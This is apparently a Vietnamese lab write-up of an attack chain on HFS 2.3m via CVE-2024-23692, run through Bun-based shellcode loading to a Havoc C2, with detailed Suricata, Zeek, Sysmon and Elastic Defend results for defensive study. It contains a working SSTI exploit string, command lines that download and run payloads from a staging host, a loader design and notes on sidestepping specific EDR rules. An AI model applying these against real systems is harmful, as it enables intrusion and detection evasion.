# Kịch bản 7 — Góc nhìn kẻ tấn công: HFS 2.3m → BYOSI (Bun) → C2 Havoc

> **Ghi chú về phạm vi.** Đây là lab tôi tự dựng trên VMware Workstation; mọi máy, tài khoản và log đều do tôi kiểm soát. Tôi viết lại từ góc nhìn người trực tiếp thao tác, chỉ để phục vụ báo cáo và nghiên cứu phòng thủ — không nhằm cung cấp hướng dẫn tấn công ngoài môi trường thật.

**Ngày:** 27/12/2026. **Cửa sổ số liệu chính:** 12:20–12:55 UTC (19:20–19:55 +07). Các lần thử msf (03:35–07:01Z), `--ps` (10:30–11:00Z) và Deno (11:28Z) nằm ngoài cửa sổ này. Giờ ghi theo UTC, trừ chỗ ghi rõ +07.

Tôi là người dựng cả hai phía: tôi chọn nạn nhân, tôi bật EDR, tôi cũng là người gõ từng request. Vì vậy bài này không phải "red team vs blue team"; nó là ghi chép của người tấn công trong lab của mình — kể cả những chỗ tôi làm sai và những chỗ tôi biết mình đã bị bắt. Số liệu lấy từ [evidence/s7-findings.md](evidence/s7-findings.md) và [evidence/s7-elastic-evasion.md](evidence/s7-elastic-evasion.md); bản báo cáo đầy đủ ở [doc-4.7.md](doc-4.7.md), quá trình nâng cấp v0 → v3 ở [evolution-msf-to-byosi.md](evolution-msf-to-byosi.md). Một số chi tiết v0 (tên exe tạm, `certutil`, pipe `xnfpta`, mốc +07) lấy từ evolution — truy vấn ES ngày 27/12 (index `.ds-logs-endpoint.alerts-*`); chi tiết YARA của `Windows.Trojan.Generic` lấy từ [readme.md](readme.md) §8 (mục "Vì sao Windows.Trojan.Generic").

## Tóm tắt nếu chỉ đọc một đoạn

- Tôi có foothold bằng một GET khai thác SSTI của HFS 2.3m, chạy dưới user `windows` — **không elevated**.
- Tôi thử ba đường lên C2: msf/meterpreter (bỏ), Deno (bỏ), Bun + `bun:ffi` (giữ, có 3 session Havoc).
- Trong cửa sổ 12:20–12:55Z, tầng mạng ghi **193** alert Suricata (22 CVE-2024-23692, 3 Havoc TLS), 74 `zeek.http`, 74 `zeek.file`, 54 kết nối .130→.100.1 (subset của 103 `zeek.conn`), 3 `zeek.ssl`; tầng host ghi **138** process create và **7** alert Elastic Defend / **5** rule.
- Tôi **không** vượt qua được EDR: memory signature `Windows.Trojan.Generic` vẫn bắn, và lần chạy 12:51 còn sinh thêm hai rule hành vi. Tôi chỉ tránh được 3 thứ cụ thể (bỏ PowerShell, đổi Deno → Bun, đặt Bun dưới `C:\Program Files`), và cả ba đều phải nói kèm điều kiện.
- Tôi dừng ở session C2. Discovery và exfil chưa chạy.

## 1. Chuẩn bị: tôi muốn gì và lab có gì

Tôi không dùng Kali. Attacker là **Ubuntu 24.04 WSL2** trên chính máy host Windows của tôi (Kali trong lab đã tắt) — một phần vì tôi muốn thử luôn câu "attacker không cần một VM riêng", phần vì WSL có sẵn mọi thứ tôi cần: Python, Havoc teamserver, một web server staging. Hệ quả tôi biết trước nhưng vẫn phải chấp nhận: WSL nằm sau NAT, nên trên dải VMnet2 mọi thứ tôi làm sẽ hiện ra với IP của adapter host `192.168.100.1`, không phải IP WSL. Chi tiết ở mục 6.

Lab có:

| Thành phần | Vai trò trong lab của tôi |
|---|---|
| Windows 10 **DESKTOP-A0IFTCS** — `192.168.100.130` (VMnet2), `192.168.182.130` (VMnet8) | Nạn nhân; HFS 2.3m chạy cổng 80 dưới user `windows`; có Elastic Agent, Elastic Defend, Sysmon |
| Security Onion — `192.168.182.10` | Cảm biến + SOC: Suricata, Zeek, PCAP trên `ens224` (VMnet2) |
| Máy host — adapter VMnet2 `192.168.100.1` | Cửa vào dải dữ liệu của tôi; portproxy 443/8080 → WSL |
| WSL2 — `172.22.72.179` (NAT) | Nơi tôi chạy PoC, staging HTTP 8080, Havoc teamserver |

Mục tiêu tôi đặt ra từ đầu, không phải chỉ "có shell":

1. **có session C2** — nhìn thấy host trong Havoc, chạy được lệnh;
2. **không bị EDR chặn** — nghĩa là tiến trình còn sống, C2 còn kết nối;
3. **không để lại nhiều artifact** — tôi không muốn một danh sách `.exe` ngẫu nhiên trong `%TEMP%`, không `certutil`, không `powershell -enc`, không thêm listener rời.

Từ mục tiêu đó tôi chọn hướng "runtime có chữ ký số + shellcode trong bộ nhớ" (BYOSI). Tôi biết EDR đang chạy cả behavior lẫn memory; tôi kỳ vọng **ít alert hơn** msf, chứ không kỳ vọng im lặng tuyệt đối. Chi tiết quan trọng: để HFS không bị xoá, policy Elastic Defend đã được chuyển `windows.malware.mode` từ *prevent* → *detect*; behavior và memory vẫn bật (theo [evidence/s7-elastic-evasion.md](evidence/s7-elastic-evasion.md)). Tôi nói trước điều này vì nó là chìa khoá cho kết quả ở mục 5: C2 sống được **không** phải vì tôi né được EDR.

## 2. Trinh sát: tìm web server, nhận HFS

Tôi mở `http://192.168.100.130:80` từ trình duyệt trong lab. Trang trả về là giao diện quen thuộc của **HFS — HttpFileServer**, banner/title ghi **2.3m**. Đó là bước trinh sát đủ dùng: một web server cũ, đang chạy dưới quyền user thường, trên cổng 80.

Tôi không cần scan sâu. Với HFS 2.3m, hướng tôi nhắm là **CVE-2024-23692** — lỗi **SSTI (Server-Side Template Injection)** qua tham số `search`. Lý do tôi chọn nó cho lab:

- không cần đăng nhập, khai thác bằng rất ít request (một GET);
- không cần upload webshell, không cần mở thêm cổng trên nạn nhân;
- lệnh đi kèm trong chính query string, nên tôi kiểm chứng được là lớp mạng có đọc ra hay không.

Tôi đã có sẵn mẫu PoC của cộng đồng (`verylazytech/CVE-2024-23692`) để đối chiếu. Nhưng tôi không dùng thẳng: tôi tự viết lại thành script Python để kiểm soát từng tham số, vì tôi cần biết chính xác request nào chạy lệnh nào.

## 3. Foothold: PoC SSTI viết tay, và ba lỗi tôi tự sửa

### 3.1. PoC: `search` chứa template, `cmd` chứa lệnh

Cách HFS 2.3m dính lỗi: tham số `search` được ghép vào nội dung trước khi HFS xử lý template. PoC của tôi gửi một GET dạng:

    /?n=%0A&cmd=<lệnh URL-encoded>&search=%25xxx%25url%25:%password%}{.exec|{.?cmd.}|timeout=15|out=abc.}{.break.}

Các mảnh tôi cần hiểu để tự sửa:

- `%25` → `%`, kích hoạt symbol `%url%` để phần URL được echo vào template;
- `:%password%}` thoát escape và chèn được macro;
- `{.exec|{.?cmd.}|timeout=15|out=abc.}` lấy chuỗi lệnh từ tham số `cmd` rồi chạy;
- `{.break.}` chặn HFS xử lý template lần nữa.

Script nằm ở [scripts/hfs_cve2024_23692.py](scripts/hfs_cve2024_23692.py). Script có `--show` để in output, `--ps` để dùng `powershell -enc`. Tôi giữ các chế độ này để đối chiếu, nhưng mặc định là **plain `cmd /c`, không in output, có `{.break.}`**.

Request khai thác đầu tiên chạy được là **12:26:53Z** (tải `stage.bat`). Sau đó là loạt thử 12:29:20–12:30:08Z với `echo`, `type`, `dir`, `curl` để xác nhận tôi chạy được lệnh. Tôi chưa có C2, chưa có persistence — chỉ có một foothold.

**Foothold đó là gì:** Sysmon sau này cho thấy **86/86** tiến trình `cmd.exe` có parent là `hfs.exe` và `user.name: windows` (ví dụ `cmd.exe /c whoami` lúc 12:28:05.666Z). Nói cách khác, tôi có **command execution dưới user `windows`**, cùng token với HFS — **không elevated**. Điểm này quan trọng cho mục 5, vì nó chính là lý do tôi không tự đưa `bun.exe` vào `C:\Program Files` được.

### 3.2. Vì sao tôi bỏ `powershell -enc` sang `cmd /c`

Bản PoC gốc dùng `powershell -enc` (base64 UTF-16LE). Tôi chạy thử chế độ `--ps` để biết cảm biến bắt gì. Trong cửa sổ chính, **12:33:58Z** bắn alert **`Suspicious PowerShell Execution`** (rule `65784f6e…`); trước đó, đợt thử `--ps` 10:30–11:00Z đã sinh **35 alert** PowerShell (tổng cả ngày 36, gồm alert 12:33:58). Repo có tới **2 rule PowerShell** (`Suspicious PowerShell Execution` và `Suspicious PowerShell Execution via Windows Scripts`); tôi chỉ chạm rule đầu, nhưng một cái là đủ.

Tôi bỏ `-enc`, chuyển mặc định sang **`cmd /c`**. Lý do:

- `-enc` không che được gì với host telemetry: EDR vẫn có command line; nó chỉ thêm một alert;
- tôi cần dữ liệu để kiểm chứng lớp mạng đọc được lệnh (lệnh nằm nguyên trong `cmd=`), nên tôi cố ý không mã hoá;
- nó dẫn tới một chuỗi nhìn rất giống "tấn công" trong mắt SOC: `hfs.exe → cmd.exe → powershell.exe -enc ...`. Tôi muốn chuỗi gọn hơn.

Từ đây, `--ps` chỉ còn là chế độ đối chiếu; mọi lệnh tôi dùng cho kịch bản đi bằng `cmd /c`.

### 3.3. Sai lầm thiếu `{.break.}`: một request, bảy lần chạy

Ban đầu tôi tưởng mạng chậm hoặc curl bị retry, vì tôi thấy tải `stage.bat` nhiều lần. Kiểm tra lại thì đúng là do template: **thiếu `{.break.}`** thì HFS xử lý lại chuỗi `search` sau mỗi macro, nên một request có thể chạy lệnh nhiều lần.

Bằng chứng tôi đo được: **7 lần tải `stage.bat` trong một request**, ghi ở **12:29:57** và **12:34:34**; cửa sổ 15 phút 11:16–11:31Z có **14 `cmd.exe` + 7 `deno.exe`**. Chính lỗi này cũng giải thích vì sao Deno chạy 7 lần lúc 11:28Z chứ không phải tôi cố chạy 7 lần. Sau khi thêm `{.break.}`: **1 request = 1 tiến trình**.

Đây là lỗi của tôi, và nó làm số liệu bị nhiễu: 193 alert / 74 `zeek.http` trong cửa sổ không phải một lần chạy sạch, mà gồm các lần thử/sửa PoC. Các bảng về sau phải nói rõ điều đó.

### 3.4. Lỗi ShellExecute với dấu chấm

Mẫu cũ tôi dùng là nhánh exec trần `{.exec|{.?cmd.}.}`. Với `echo hi` hay `whoami` nó chạy; nhưng khi lệnh có dấu chấm — `stage.bat`, `curl.exe`, `http://…` — HFS coi cả chuỗi là tên tệp rồi gọi ShellExecute, và fail. Tôi đoán ban đầu là do timeout hoặc lệnh dài; thực ra vấn đề là nhánh exec.

Tôi chuyển sang nhánh **captureExec**: `{.exec|{.?cmd.}|timeout=15|out=abc.}`. Từ đó lệnh có dấu chấm chạy được. `--show` giữ khối `RESULT`/`{.^abc.}` để in output nhưng **thiếu `{.break.}`** nên chạy lặp; tôi chỉ dùng nó cho lệnh vô hại, không dùng để chạy payload.

Sau ba sửa đổi trên, foothold của tôi là: một GET = một lệnh `cmd /c`, chạy dưới `windows`, không output. Bản thân shellcode và bước thực thi thì không ghi xuống đĩa — nhưng tôi đã tải file xuống trước đó (stage.bat 293 B lúc 12:26:53, rồi bun.exe, bun_loader.js, run_bun.bat, demon.x64.bin — evidence §2.1–2.2), nên không thể nói "không có file rơi". Bước tiếp theo là từ foothold đó lên C2.

## 4. Thử đến C2: msf → Deno → Bun

Thứ tự thời gian hơi khó kể: msf (v0) đã chạy trước khi tôi viết PoC (03:35–07:01Z), còn Deno (11:28Z) chạy trước khi PoC hoàn chỉnh. Tôi kể cả ba ở đây để thấy vì sao tôi loại dần.

### 4.1. (a) msf `rejetto_hfs_rce_cve_2024_23692` + meterpreter — chạy được nhưng "bẩn"

Đây là lần đầu tôi chứng minh được khai thác: dùng module msf `rejetto_hfs_rce_cve_2024_23692` rồi meterpreter. Nó hoạt động, nhưng tôi bỏ vì đúng những gì tôi muốn tránh:

- **Payload rơi đĩa:** alert endpoint ghi hai tệp `QPjCeaSE.exe` (10:35 +07) và `HwlrPHpjVfLW.exe` (13:40 +07) trong `%TEMP%`, không có chữ ký số. Command line có `certutil -urlcache -f http://172.22.72.179:8080/… %TEMP%\HwlrPHpjVfLW.exe` rồi `start /B` tệp đó.
- **`getsystem` để lại dấu ấn rất đặc trưng:** 10:48 +07, `cmd.exe /c echo xnfpta > \\.\pipe\xnfpta` (cha `services.exe`) → rule `Privilege Escalation via Named Pipe Impersonation`. Tôi không cần quyền SYSTEM cho mục tiêu "có session"; đây là rủi ro tôi tự chuốc.
- **Reflective shellcode:** `Shellcode Injection` (memory threat) và `Unbacked Shellcode from Unsigned Module` lặp lại nhiều lần. Cả ngày 27/12 có **95** alert `Unbacked Shellcode from Unsigned Module` và **10** `Windows.Trojan.Metasploit`.
- **Con số cuối cùng:** UI Elastic hiển thị **147 alert Critical lúc 13:57 +07** (lúc đó mới chỉ có vòng msf), và **265 alert endpoint cả ngày**. 147 Critical đủ để nhấn chìm 22 alert CVE + 3 alert C2 — là những thứ tôi muốn SOC nhìn thấy trong kịch bản này.

Tôi bỏ msf. Ba lý do, theo thứ tự quan trọng với tôi: (1) quá nhiều artifact, mỗi bước là một cụm alert; (2) mất câu chuyện BYOSI, vì meterpreter/loader không có chữ ký số; (3) tệp trong `%TEMP%` không cho thấy mối liên hệ trực tiếp với HFS, nên rất khó kể chuỗi "web → C2" cho gọn.

*Ghi chú để không nhầm số:* **147** là alert Critical trên UI lúc 13:57 +07; **265** là tổng cả ngày gồm mọi vòng (msf, PoC, Deno, Bun); **7 alert / 5 rule** là của riêng cửa sổ 12:20–12:55Z. Deno 7 alert (11:28Z) nằm ngoài cửa sổ.

### 4.2. (b) Deno BYOSI — 7 lần chạy, 7 alert

Tôi muốn giữ "runtime ký số + shellcode trong bộ nhớ", nên thử **Deno**. Ý tưởng giống nhau: loader JS dùng FFI (`Deno.dlopen` với kernel32/msvcrt), `VirtualAllocExNuma` cấp vùng RWX, `memcpy` shellcode vào, gọi shellcode qua callback `EnumUILanguagesW`.

Thực tế:

- Sysmon ghi **7** tiến trình `deno.exe` lúc **11:28:44–11:28:56Z**, command line `"C:\Users\windows\deno.exe" run --allow-net --allow-ffi http://192.168.100.1:8080/loader.js`.
- Elastic Defend bắn **7** alert **`Suspicious JavaScript Execution via Deno`** (rule `ff18d24b…`) lúc **11:28:50–11:28:57Z**, `event.type: ["info","allowed"]`.
- Cùng lúc Deno còn sinh **28** `Windows API via a CallBack Function`, **7** `Shellcode API behavior from a signed module`, **7** `Library Loaded via a CallBack Function`, **7** `Shellcode Fluctuation via CallBack`.

Tôi ghi đúng một chi tiết dễ gây tranh cãi: TOML của rule Deno có action `kill_process`, nhưng alert thực tế tôi đo được là `allowed` — detect, không chặn. Tôi không lý giải thêm, chỉ ghi lại thực tế.

**Vì sao tôi bỏ:** rule nhắm thẳng `deno.exe`/chữ ký Deno Land và command line chứa `*http*` (hoặc `*eval(*`, `*javascript*import*`). Tôi đã dùng đúng cả hai thứ đó. Chữ ký số không cứu được khi rule được viết riêng cho runtime đó. Tôi cần một runtime ký số khác, chưa có rule Windows tương đương trong repo.

### 4.3. (c) Bun v1.5.0 + `bun:ffi` — đường tôi giữ lại

Tôi chuyển sang **Bun v1.5.0** (`bun.exe`, 162.563.160 B, Authenticode: `O=Codeblog CORP`, DigiCert). Loader [scripts/bun_loader.js](scripts/bun_loader.js) dùng `bun:ffi`:

1. `fetch` `demon.x64.bin` từ `http://192.168.100.1:8080`;
2. `VirtualAllocExNuma` cấp vùng RWX (`MEM_COMMIT|MEM_RESERVE`, `PAGE_EXECUTE_READWRITE`);
3. `memcpy` shellcode vào;
4. gọi shellcode qua callback `EnumUILanguagesW`; giữ tiến trình sống bằng `setInterval`.

Demon shellcode tôi sinh từ listener Havoc (Hosts = `192.168.100.1`, PortBind = PortConn = 443): `demon.x64.bin` **101.375 B**, SHA256 `cc34518ef49518635bd4786c283824455e7a2b81b2c320e9dfe4ceac3d49a705`, chứa chuỗi `192.168.100.1`.

Bun chạy **3 lần**:

| Giờ (UTC) | Đường dẫn | Parent |
|---|---|---|
| 12:34:53 | `"C:\Users\windows\bun.exe" run "C:\Users\windows\bun_loader.js"` | cmd.exe |
| 12:39:39 | `"C:\Program Files\Bun\bun.exe" run "C:\Users\windows\bun_loader.js"` | cmd.exe |
| 12:51:46 | `"C:\Program Files\Bun\bun.exe" run "C:\Users\windows\bun_loader.js"` | cmd.exe |

Kết quả: **3 session Havoc** (`bun.exe`), kết nối C2 ở `192.168.100.1:443`. Như vậy yêu cầu (1) — có session — đã đạt. Nhưng câu hỏi (2) "không bị EDR chặn" và (3) "ít artifact" cần nhìn kỹ hơn, ở mục 5.

## 5. Né AV/EDR: tôi tránh được gì và vẫn bị bắt gì

### 5.1. Nói thẳng trước

**Tôi không vượt qua được toàn bộ EDR.** Cái tôi làm là thay đổi *những rule nào bắn*, không phải làm cho host im lặng. Elastic Defend vẫn thấy `bun.exe`, vẫn thấy shellcode trong bộ nhớ, và cả ngày hôm đó host có **265 alert**. Ba session Havoc xuất hiện nhưng không phải cả ba còn "sống": hai session (pid 15180, 13236) hiển thị *unresponsive*, chỉ session `3aad3364` (pid 16880) *healthy*; trong ba lần kết nối 443, hai lần trước đã đóng (RSTO) và chỉ kết nối lúc 12:51 còn mở (host thấy ESTABLISHED). C2 còn kết nối được vì policy đang để `windows.malware.mode = detect` (để HFS không bị xoá) — alert ghi `allowed`, detect chứ không chặn. Nếu policy ở prevent, tôi **không có bằng chứng** session sẽ sống.

Thêm một điểm về AV: Windows Defender trên máy vẫn bật real-time, Tamper Protection = True; Elastic Defend không thay thế Defender (không bật *Register as antivirus*; malware mode là detect). Lab có đặt exclusion cho `C:\hfs` và `C:\Program Files\Bun` (ghi trong [readme.md](readme.md) §8). Vì vậy "payload không bị AV xoá" không phải bằng chứng tôi né được AV; tôi không thử và không có bằng chứng về việc né Defender.

### 5.2. Ba thứ tôi tránh được — và điều kiện của từng cái

1. **PowerShell.** Bỏ `--ps`, dùng `cmd /c`. Trong cửa sổ chỉ còn đúng 1 alert PowerShell lúc 12:33:58 (từ lần `--ps` cuối); cả ngày 36 alert, 35 trong số đó là các lần thử `--ps` trước 12:00Z. Sau khi bỏ, không tái diễn.
2. **Deno → Bun.** Rule Deno viết riêng cho `deno.exe`/chữ ký Deno; repo không có rule Windows tương đương cho Bun, nhưng Bun vẫn là binary ký số. Đây là tránh một rule cụ thể, không phải tránh EDR nói chung.
3. **Vị trí `bun.exe`.** Rule **`Shellcode API behavior from a signed module`** (`947ad28a…`) loại trừ `protection_provenance_path` dưới `c:\program files\*` (và `c:\program files (x86)\*`). Khi Bun ở `C:\Users\windows\bun.exe`, alert bắn lúc **12:34:58**; khi chuyển sang `C:\Program Files\Bun\bun.exe`, alert này **hết** ở lần 12:39. **Nhưng** token của HFS là token user thường: tôi thử tạo tệp trong `C:\Program Files` thì fail. Muốn đặt Bun vào đó tôi phải dùng quyền admin ngoài luồng để chép trước. Nói cách khác, đây là **giả định của lab** (đã có quyền admin/pre-install), không phải thứ đường khai thác HFS mang lại. Không có admin thì lần 12:34 lặp lại và signed-module vẫn bắn.

Ngoài ra, hai rule không bắn vì điều kiện của chúng không khớp: `Ingress Tool Transfer via CURL` (curl nằm trong `stage.bat`, parent command line là `cmd /c C:\…\stage.bat`, không chứa "curl") và `Shellcode Execution via a CallBack Function` (đòi module cuối không tin cậy/không ký; Bun ký số nên không khớp). Tôi ghi nhận đây là may mắn do cách dựng, không phải "kỹ thuật né".

### 5.3. Những gì vẫn bắt tôi

- **`Windows.Trojan.Generic`** (`9997489c…`, `memory_signature`): bắn **12:35:01**, **12:39:45**, **12:51:49**. Đây là quét bộ nhớ trên shellcode Demon; `event.type: ["info","start","allowed"]` — detect, không chặn. Tôi không né. Rule này dùng 12 chuỗi 4 byte là hằng số hash của API ntdll (`LdrLoadDll`, `NtAllocateVirtualMemory`, `NtCreateThreadEx`, `NtProtectVirtualMemory`, …), điều kiện "4 of them"; Demon có ≥4 hằng số đó nên memory scan thấy. Nó là chữ ký bộ nhớ, không phải rule hành vi — đổi runtime hay ẩn console đều không ảnh hưởng. Muốn né tôi sẽ phải làm <4 hằng số xuất hiện (sửa/rebuild Demon), dùng payload khác, hoặc sleep obfuscation — tôi **chưa làm**.
- **Hai rule hành vi ở lần 12:51** (khi Bun chạy từ Program Files): **`Library Loaded via a CallBack Function`** (`fae9f554…`) và **`Execution from Suspicious Stack Trailing Bytes`** (`0a26ccb6…`), đều lúc **12:51:47**. Tôi không né được bằng đường dẫn; lần chạy 12:51 đẩy tổng lên 7 alert.

Tổng trong cửa sổ: **7 alert / 5 rule** (PowerShell, signed-module, Generic, Library Loaded, Stack Trailing Bytes). Tôi không đạt được "0 alert"; tôi chỉ đổi được danh sách alert. Nếu ai hỏi "BYOSI có né được EDR không", câu trả lời của tôi là **không**, và bảng dưới đây là lý do.

### 5.4. Bảng: tôi đã thử / EDR bắt gì / tôi sửa gì

| Tôi đã thử | EDR/telemetry bắt gì | Tôi sửa gì |
|---|---|---|
| v0: msf `rejetto_hfs_rce_cve_2024_23692` + meterpreter; `QPjCeaSE.exe` (10:35 +07), `HwlrPHpjVfLW.exe` (13:40 +07) trong `%TEMP%`; `certutil -urlcache`; `getsystem` → named pipe `xnfpta` (10:48 +07) | UI **147 Critical lúc 13:57 +07**; cả ngày 95 `Unbacked Shellcode from Unsigned Module`, 10 `Windows.Trojan.Metasploit`, 1 `Privilege Escalation via Named Pipe Impersonation`, … | Bỏ msf; tự viết PoC SSTI; từ 12:26:53 chỉ dùng `cmd /c` + Bun ký số |
| `powershell -enc` (`--ps` của PoC) | 35 alert `Suspicious PowerShell Execution` trước 12:00Z; thêm 1 lúc **12:33:58** | Mặc định `cmd /c`; bỏ `-enc` |
| Template thiếu `{.break.}` | Không phải rule EDR, nhưng host ghi 7 lần tải `stage.bat` trong một request (12:29:57, 12:34:34); 15 phút 11:16–11:31Z có 14 `cmd` + 7 `deno` | Thêm `{.break.}` → 1 request = 1 tiến trình |
| `{.exec\|{.?cmd.}.}` (exec trần) | Không có alert; lệnh chứa dấu chấm fail vì HFS gọi ShellExecute | Chuyển sang `{.exec\|{.?cmd.}\|timeout=15\|out=abc.}` (captureExec) |
| Deno + `loader.js` (11:28Z) | 7 alert `Suspicious JavaScript Execution via Deno` (`ff18d24b…`), `allowed`; kèm 28 `Windows API via a CallBack Function`, 7 `Shellcode API behavior from a signed module`, 7 `Library Loaded via a CallBack Function`, 7 `Shellcode Fluctuation via CallBack` | Bỏ Deno, chuyển sang Bun |
| Bun lần 1 từ `C:\Users\windows\bun.exe` | 12:34:58 `Shellcode API behavior from a signed module` (`947ad28a…`); 12:35:01 `Windows.Trojan.Generic` (`9997489c…`) | Chép Bun sang `C:\Program Files\Bun\` (cần admin) rồi chạy lại |
| Bun lần 2–3 từ `C:\Program Files\Bun\` | 12:39:45 chỉ còn `Windows.Trojan.Generic`; 12:51:47 thêm `Library Loaded via a CallBack Function` (`fae9f554…`) + `Execution from Suspicious Stack Trailing Bytes` (`0a26ccb6…`); 12:51:49 `Windows.Trojan.Generic` | Không sửa được; chấp nhận bị báo (detect, không block) |
| `curl` nằm trong `stage.bat` | `Ingress Tool Transfer via CURL` không bắn (parent command line không chứa "curl") | Không phải sửa — chỉ là tránh một rule cụ thể |
| Gọi shellcode qua callback `EnumUILanguagesW` | `Shellcode Execution via a CallBack Function` không bắn (Bun ký số/trusted); `Library Loaded via a CallBack Function` và `Execution from Suspicious Stack Trailing Bytes` vẫn bắn lần 12:51 | Không sửa được hai rule sau |

**Tóm lại mục 5:** tôi tránh được 3 thứ (PowerShell; Deno; vị trí `c:\program files\*`) và **không** tránh được memory signature + hai rule callback/stack. Tôi không có quyền admin từ HFS; tôi không có bằng chứng né được Defender; và C2 sống được vì policy detect. Tôi không nói "BYOSI né được EDR".

## 6. C2 Havoc và chuyện NAT của WSL

### 6.1. Listener và đường đi

Havoc teamserver của tôi nghe `0.0.0.0:40056`; listener HTTPS có **Hosts = `192.168.100.1`**, **PortBind = PortConn = 443**. Demon được sinh lại theo listener đó (SHA256 `cc34518e…`). Tôi bind `0.0.0.0` nhưng Hosts phải là `192.168.100.1`, vì đó là địa chỉ nạn nhân gọi được.

Vấn đề là WSL nằm sau NAT của host: nạn nhân không với tới `172.22.72.179` trực tiếp. Tôi bật portproxy trên host:

    netsh interface portproxy add v4tov4 listenaddress=192.168.100.1 listenport=443  connectaddress=172.22.72.179 connectport=443
    netsh interface portproxy add v4tov4 listenaddress=192.168.100.1 listenport=8080 connectaddress=172.22.72.179 connectport=8080

và cho phép TCP 443, 8080 từ `192.168.100.0/24`. Nhờ vậy nạn nhân gọi `192.168.100.1:443` (C2) và `192.168.100.1:8080` (staging) dù WSL không có địa chỉ trên dải VMnet2.

Hệ quả tôi phải chấp nhận, và là điều tôi muốn người đọc ghi nhớ: **trên VMnet2, source IP của mọi lưu lượng tôi tạo là `192.168.100.1`** — adapter host — không phải IP attacker. Havoc client hiển thị External `172.22.64.1` (NAT của WSL), Internal `192.168.182.130`. Đây là giới hạn của lab, không phải đặc điểm của tấn công ngoài đời.

*Hình: listener Havoc — Hosts = 192.168.100.1, PortBind/PortConn = 443, bind 0.0.0.0 ([evidence/s7-01-havoc-listener.png](evidence/s7-01-havoc-listener.png)).*

### 6.2. Session

Havoc client nhận **3 session** `bun.exe`:

| ID | External | Internal | User | Computer | Process | PID |
|---|---|---|---|---|---|---|
| 4baa9496 | 172.22.64.1 | 192.168.182.130 | windows | DESKTOP-A0IFTCS | bun.exe | 15180 |
| 222d40a6 | 172.22.64.1 | 192.168.182.130 | windows | DESKTOP-A0IFTCS | bun.exe | 13236 |
| 3aad3364 | 172.22.64.1 | 192.168.182.130 | windows | DESKTOP-A0IFTCS | bun.exe | 16880 |

Trên host, `Get-NetTCPConnection` cho thấy `192.168.100.130:53370 → 192.168.100.1:443` ở trạng thái **ESTABLISHED** — đó là kết nối thứ 3 (lúc 12:51); hai kết nối 443 trước đã đóng (RSTO). Vậy là từ phía tôi: 3 lần chạy Bun → 3 session, trong đó kết nối gần nhất còn mở.

*Hình: Havoc client — 3 session `bun.exe` ([evidence/s7-02-havoc-sessions.png](evidence/s7-02-havoc-sessions.png)).*

## 7. Kết quả nhìn từ phía tôi

Tôi không chỉ hỏi "có session không" mà còn xem lại chính telemetry của lab để biết mình đã để lại gì.

### 7.1. Suricata — 193 alert

Trong cửa sổ 12:20–12:55Z: **193 alert**. Những cái đúng với câu chuyện:

- **22** `ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template Injection (CVE-2024-23692)` — mỗi request khai thác của tôi;
- **3** `ET ATTACK_RESPONSE Havoc/Sliver Framework TLS Certificate Observed` lúc **12:34:59.792**, **12:39:43.784**, **12:51:48.795Z** — đúng lúc C2 bắt tay.

Phần còn lại là alert phụ trợ do tôi tải file: 52 `SimpleHTTP ServerBanner`, 49 `curl User-Agent to Dotted Quad`, 22 `Rejetto HTTP File Server Response`, 4 rule PE/.bin ×9 (36), 3 `Generic .bin download`, và vài rule khác. Con số 193 khá ồn, nhưng 22 + 3 là tín hiệu chính; phần lớn còn lại đến từ "tôi dùng Python SimpleHTTP + curl + tải PE/bin".

### 7.2. Zeek — bằng chứng dựng lại phiên

| Dataset | Số | Điều tôi thấy |
|---|---|---|
| `zeek.http` | 74 | 22 request exploit `GET /?…&cmd=…&search=…`, 200 OK; lệnh nằm nguyên trong URI |
| `zeek.file` | 74 | kích thước/md5 của `stage.bat` 293 B, `bun_loader.js` 1.458 B, `run_bun.bat` 136 B, `demon.x64.bin` 101.375 B; `bun.exe` 162.563.160 B (không có md5 do kích thước) |
| `zeek.conn` | 54 (.130→.100.1) | 52×8080 (tải file), 2×443 (đã đóng; kết nối thứ 3 còn mở nên chưa có bản ghi) |
| `zeek.ssl` | 3 | 3 lần bắt tay TLS tới C2, SNI null (kết nối theo IP) |

Tôi để ý một chi tiết: Suricata báo **3** chứng chỉ Havoc, nhưng `zeek.conn` chỉ có **2** kết nối 443 đã đóng — vì kết nối 12:51 còn mở khi tôi truy vấn. Nếu chỉ đếm `zeek.conn` port 443 sẽ thiếu một kết nối; đọc kèm `zeek.ssl` / alert Suricata mới đủ.

### 7.3. Sysmon + Elastic Defend

- **138** sự kiện Sysmon Process Create: **86** `cmd.exe`, **49** `curl.exe`, **3** `bun.exe`. Toàn bộ 86 `cmd.exe` có parent `hfs.exe` và user `windows`. Đây là thứ cho phép dựng lại chuỗi `hfs.exe → cmd.exe → curl.exe / bun.exe` — thứ mà lớp mạng không có.
- **7** alert Elastic Defend / **5** rule trong cửa sổ (bảng ở mục 5.3–5.4).
- Ngoài cửa sổ: **7** alert Deno (11:28Z). Cả ngày: **265** alert endpoint; 147 Critical lúc 13:57 +07 là thời điểm vòng msf vừa xong. Các con số cả ngày gồm nhiều vòng, không phải một lần chạy sạch.

### 7.4. Đối chiếu hai lớp

| Câu hỏi | Mạng (Suricata · Zeek · PCAP) | Host (Sysmon · Defend) |
|---|---|---|
| Có hoạt động không? | Có — 22 request exploit, 193 alert, kết nối tải file, 2 kết nối C2 đã đóng (kết nối thứ 3 còn mở) | Có — 138 process create, 7 alert |
| Lệnh gì được chạy? | **Thấy** — nằm trong `cmd=` của URI | **Thấy** — command line đầy đủ |
| Tiến trình nào? | Không thấy tên tiến trình; suy từ lệnh | `hfs.exe → cmd.exe → curl.exe / bun.exe` |
| Tải gì về? | `zeek.file`: kích thước, md5 (bun.exe 162.563.160 B, demon 101.375 B) | File + hash |
| Có shellcode trong RAM? | Không thấy | **Có** — memory signature bắt đầu từ lúc `bun.exe` chạy |
| Kênh C2? | **Thấy** — TLS tới `192.168.100.1:443`, chứng chỉ Havoc | `bun.exe` + memory alert; network telemetry của Defend trong cửa sổ chưa kiểm chứng |
| Ai chạy, user nào? | Không có trường người dùng | `windows`; Havoc hiển thị `windows@DESKTOP-A0IFTCS` |

